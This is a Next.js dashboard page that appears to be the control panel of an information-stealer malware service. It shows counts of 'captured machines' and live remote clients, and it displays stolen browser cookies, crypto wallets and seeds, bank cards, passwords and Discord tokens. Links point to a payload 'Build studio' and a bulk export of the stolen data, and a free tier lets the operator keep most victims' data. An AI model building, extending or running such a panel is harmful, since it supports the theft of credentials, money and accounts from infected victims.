import Link from "next/link";
import {
  ArrowUpRight,
  Bell,
  ChevronRight,
  Hammer,
  Lock,
  MonitorSmartphone,
  ScrollText,
  Settings2,
  ShieldCheck,
  Sparkles,
  UserRound,
} from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card } from "@/components/ui/card";
import { SessionBars } from "@/components/charts/session-bars";
import { cn, formatDate, shortDate, timeAgo } from "@/lib/utils";
import { dataOwnerId } from "@/lib/operator";
import { isMasked } from "@/lib/visibility";

export const metadata = { title: "Overview" };
export const dynamic = "force-dynamic";

export default async function DashboardPage() {
  const user = await requireUser();
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();

  const now = new Date();
  const startToday = new Date(now);
  startToday.setHours(0, 0, 0, 0);
  const startYesterday = new Date(startToday);
  startYesterday.setDate(startYesterday.getDate() - 1);
  const since = new Date(now.getTime() - 13 * 86400000);
  since.setHours(0, 0, 0, 0);

  const [
    totalSessions,
    today,
    yesterday,
    lastSession,
    online,
    sessionTimes,
    changelog,
    cookieCount,
    newestCookies,
    walletCount,
    cardCount,
    discordCount,
  ] = await Promise.all([
    db.session.count({ where: { ownerId } }),
    db.session.count({ where: { ownerId, lastSeen: { gte: startToday } } }),
    db.session.count({ where: { ownerId, lastSeen: { gte: startYesterday, lt: startToday } } }),
    db.session.findFirst({ where: { ownerId }, orderBy: { lastSeen: "desc" } }),
    db.session.count({
      where: {
        ownerId,
        OR: [{ online: true }, { lastSeen: { gte: new Date(now.getTime() - 120000) } }],
      },
    }),
    db.session.findMany({ where: { ownerId, createdAt: { gte: since } }, select: { createdAt: true } }),
    db.changelog.findMany({ orderBy: { publishedAt: "desc" }, take: 3 }).catch(() => []),
    db.logEntry.count({ where: { ownerId, category: "cookies" } }),
    masked
      ? db.logEntry.findMany({
          where: { ownerId, category: "cookies" },
          orderBy: { createdAt: "desc" },
          take: 5,
          select: { id: true, data: true, createdAt: true },
        })
      : Promise.resolve([]),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "wallets" } }),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "creditcards" } }),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "discord" } }),
  ]);

  const days = Array.from({ length: 14 }).map((_, i) => {
    const d = new Date(since);
    d.setDate(d.getDate() + i);
    return d;
  });
  const labels = days.map((d) => shortDate(d));
  const values = days.map(
    (d) => sessionTimes.filter((l) => new Date(l.createdAt).toDateString() === d.toDateString()).length,
  );
  const period = values.reduce((a, b) => a + b, 0);

  const kpis = [
    { label: "CLIENTS", value: totalSessions.toLocaleString("en-US"), foot: "all captured machines", tone: "bg-cyan-400/70" },
    { label: "TODAY", value: today.toLocaleString("en-US"), foot: `yesterday ${yesterday}`, tone: "bg-emerald/70" },
    { label: "LAST SEEN", value: lastSession ? timeAgo(lastSession.lastSeen) : "—", foot: "latest contact", tone: "bg-violet-400/70" },
    masked
      ? { label: "COOKIES", value: cookieCount.toLocaleString("en-US"), foot: "5 visible per client", tone: "bg-amber-400/70" }
      : { label: "WALLETS", value: walletCount.toLocaleString("en-US"), foot: "operator archive", tone: "bg-amber-400/70" },
  ];

  return (
    <div className="mx-auto max-w-[1500px]">
      <div className="relative mb-5 overflow-hidden rounded-card border border-border bg-[#0A0F0C] p-5">
        <div className="pointer-events-none absolute inset-0 hero-glow opacity-80" />
        <div className="pointer-events-none absolute -right-16 -top-20 size-[280px] rounded-full bg-emerald/[0.10] blur-[70px]" />
        <div className="relative flex flex-wrap items-center justify-between gap-4">
          <div>
            <div className="mb-1.5 flex items-center gap-2 text-[10px] font-semibold uppercase tracking-[0.18em] text-emerald">
              <span className="size-1.5 rounded-full bg-emerald live-dot" /> {online} live · {totalSessions} Clients
            </div>
            <h1 className="bg-gradient-to-r from-white via-white to-emerald bg-clip-text text-[30px] font-bold leading-tight tracking-[-0.035em] text-transparent sm:text-[38px]">
              Welcome back, {user.username}
            </h1>
            {masked ? (
              <p className="mt-1.5 max-w-md text-[11.5px] text-muted">
                Free panel · 5 Cookies pro Client · alles andere beim Operator
              </p>
            ) : null}
          </div>
          <div className="flex items-center gap-2">
            <Button asChild variant="primary" size="sm" className="h-9 rounded-full px-4">
              <Link href="/logs">
                <ScrollText className="size-3.5" /> Browse logs
              </Link>
            </Button>
          </div>
        </div>
      </div>

      <div className="mt-5 grid gap-3 grid-cols-2 lg:grid-cols-4">
        {kpis.map((kpi) => (
          <Card key={kpi.label} className="relative overflow-hidden p-5">
            <span className={cn("absolute inset-x-0 top-0 h-[2px]", kpi.tone)} />
            <div className="text-[10px] font-semibold uppercase tracking-[0.12em] text-faint">
              {kpi.label}
            </div>
            <div className="mt-3 truncate text-[32px] font-bold leading-none tracking-[-0.02em]">
              {kpi.value}
            </div>
            <div className="mt-3 text-[10.5px] text-muted">{kpi.foot}</div>
          </Card>
        ))}
      </div>

      <div className="mt-4 grid gap-4 lg:grid-cols-[1fr_320px]">
        <div className="min-w-0 space-y-4">
          {masked ? (
            <Card className="overflow-hidden">
              <div className="flex items-center justify-between border-b border-border px-5 py-3">
                <div className="flex items-center gap-2">
                  <Lock className="size-3.5 text-emerald" />
                  <h2 className="text-[13px] font-semibold">Your 5 newest cookies</h2>
                </div>
                <Button asChild variant="secondary" size="sm" className="h-7">
                  <a href="/api/export/all">Download</a>
                </Button>
              </div>
              {newestCookies.length === 0 ? (
                <p className="px-5 py-6 text-[11.5px] text-muted">
                  No cookie captured yet — download the installer and run it once.
                </p>
              ) : (
                <table className="table-dense w-full">
                  <thead>
                    <tr>
                      <th>Domain</th>
                      <th>Name</th>
                      <th>Value</th>
                      <th>Time</th>
                    </tr>
                  </thead>
                  <tbody>
                    {newestCookies.map((row) => {
                      const d = row.data as Record<string, string>;
                      return (
                        <tr key={row.id}>
                          <td className="font-mono text-[10.5px]">{d.domain}</td>
                          <td className="text-[10.5px]">{d.name}</td>
                          <td className="max-w-[220px] truncate font-mono text-[10px] text-faint">
                            {d.value}
                          </td>
                          <td className="text-[9.5px] text-faint">{timeAgo(row.createdAt)}</td>
                        </tr>
                      );
                    })}
                  </tbody>
                </table>
              )}
            </Card>
          ) : null}

          <Card className="overflow-hidden">
            <div className="flex items-start justify-between gap-4 p-5 pb-1">
              <div>
                <h2 className="text-[15px] font-semibold">Session volume</h2>
                <p className="mt-1 text-[11.5px] text-muted">Daily sessions over the last 14 days.</p>
              </div>
              <span className="rounded-md border border-border bg-[#0D1210] px-2.5 py-1 text-[10px] text-muted">
                {period} sessions
              </span>
            </div>
            <div className="px-2 pb-4 pt-2">
              <SessionBars labels={labels} values={values} />
            </div>
          </Card>

          <Card className="p-5">
            <h2 className="text-[15px] font-semibold">Quick actions</h2>
            <p className="mt-1 text-[11.5px] text-muted">Jump straight into the area you need.</p>
            <div className="mt-4 grid gap-2.5 sm:grid-cols-2">
              {[
                { title: "Session logs", sub: "Search, filter and inspect incoming sessions", icon: ScrollText, href: "/logs" },
                { title: "Build studio", sub: "Create and manage deliverables", icon: Hammer, href: "/build" },
                { title: "Remote clients", sub: "See and connect to live clients", icon: MonitorSmartphone, href: "/remote" },
              ].map((a) => (
                <Link key={a.href} href={a.href} className="group">
                  <div className="flex h-full items-center gap-3 rounded-xl border border-border bg-[#0C110E] p-4 transition-colors hover:border-[#2B3B33] hover:bg-hover">
                    <span className="grid size-9 shrink-0 place-items-center rounded-lg bg-emerald/10 text-emerald">
                      <a.icon className="size-4" />
                    </span>
                    <div className="min-w-0 flex-1">
                      <div className="text-[12px] font-semibold">{a.title}</div>
                      <div className="mt-0.5 truncate text-[10.5px] text-muted">{a.sub}</div>
                    </div>
                    <ArrowUpRight className="size-4 shrink-0 text-faint transition-colors group-hover:text-emerald" />
                  </div>
                </Link>
              ))}
            </div>
          </Card>
        </div>

        <aside className="space-y-4">
          <Card className="overflow-hidden">
            <div className="p-5 pb-3">
              <h2 className="text-[15px] font-semibold">Account</h2>
              <p className="mt-1 text-[11px] text-muted">Your workspace identity.</p>
            </div>
            <div className="flex items-center gap-3 px-5 pb-4">
              <span className="grid size-10 place-items-center rounded-[9px] bg-emerald text-[13px] font-bold text-[#04120C]">
                {user.username.slice(0, 1).toUpperCase()}
              </span>
              <div className="min-w-0">
                <div className="truncate text-[12.5px] font-semibold">{user.username}</div>
                <div className="truncate text-[10.5px] text-muted">
                  {user.role === "ADMIN" ? "Operator · full access" : "Free · cookies only"}
                </div>
              </div>
              <Badge variant="outline" className="ml-auto">{user.plan}</Badge>
            </div>
            <div className="border-t border-border/70">
              {[
                { label: "Account & billing", href: "/settings/account", icon: UserRound },
                { label: "Feature settings", href: "/settings/features", icon: Settings2 },
                { label: "Notifications", href: "/settings/notifications", icon: Bell },
              ].map((row) => (
                <Link
                  key={row.href}
                  href={row.href}
                  className="flex items-center gap-2.5 border-b border-border/70 px-5 py-3 text-[11.5px] text-muted transition-colors last:border-b-0 hover:bg-hover hover:text-ink"
                >
                  <row.icon className="size-3.5" /> {row.label}
                  <ChevronRight className="ml-auto size-3.5 text-faint" />
                </Link>
              ))}
            </div>
          </Card>

          {masked ? (
            <Card className="p-5">
              <div className="flex items-center gap-2 text-[12px] font-semibold">
                <ShieldCheck className="size-3.5 text-emerald" /> Operator-only
              </div>
              <ul className="mt-3 space-y-1.5 text-[10.5px] leading-4 text-muted">
                <li>· Passwords & autofills</li>
                <li>· Discord tokens</li>
                <li>· Crypto wallets & seeds</li>
                <li>· Bank cards</li>
                <li>· Full cookie archive</li>
              </ul>
              <div className="mt-3 flex items-center gap-1.5 text-[9.5px] text-faint">
                <Sparkles className="size-2.5 text-emerald" /> Free accounts keep the panel + 5 cookies
              </div>
            </Card>
          ) : (
            <Card className="p-5">
              <h2 className="text-[15px] font-semibold">Operator archive</h2>
              <div className="mt-3 grid grid-cols-3 gap-2 text-center">
                {[
                  ["Cookies", cookieCount],
                  ["Wallets", walletCount],
                  ["Cards", cardCount],
                ].map(([label, value]) => (
                  <div key={String(label)} className="rounded-lg border border-border bg-[#0C110E] p-2">
                    <div className="text-[15px] font-semibold text-emerald">{value}</div>
                    <div className="text-[8.5px] uppercase tracking-wider text-faint">{label}</div>
                  </div>
                ))}
              </div>
              <p className="mt-2.5 text-[9.5px] text-faint">{discordCount} Discord tokens stored.</p>
              <Button asChild variant="primary" size="sm" className="mt-3 w-full">
                <a href="/api/export/all">Download everything</a>
              </Button>
            </Card>
          )}

          <Card className="p-5">
            <h2 className="text-[15px] font-semibold">Changelog</h2>
            <p className="mt-1 text-[11px] text-muted">What changed recently on the platform.</p>
            {changelog.length === 0 ? (
              <p className="mt-4 text-[11px] text-faint">No changelog entries yet.</p>
            ) : (
              <div className="mt-4 space-y-3">
                {changelog.map((c) => (
                  <div key={c.id} className="rounded-lg border border-border bg-[#0C110E] p-3">
                    <div className="flex items-center justify-between gap-2">
                      <span className="text-[11px] font-semibold">{c.title}</span>
                      <Badge variant="outline" className="normal-case">v{c.version}</Badge>
                    </div>
                    <p className="mt-1 text-[10px] leading-4 text-muted">{c.body}</p>
                    <div className="mt-1.5 text-[8.5px] text-faint">{formatDate(c.publishedAt)}</div>
                  </div>
                ))}
              </div>
            )}
          </Card>
        </aside>
      </div>
    </div>
  );
}
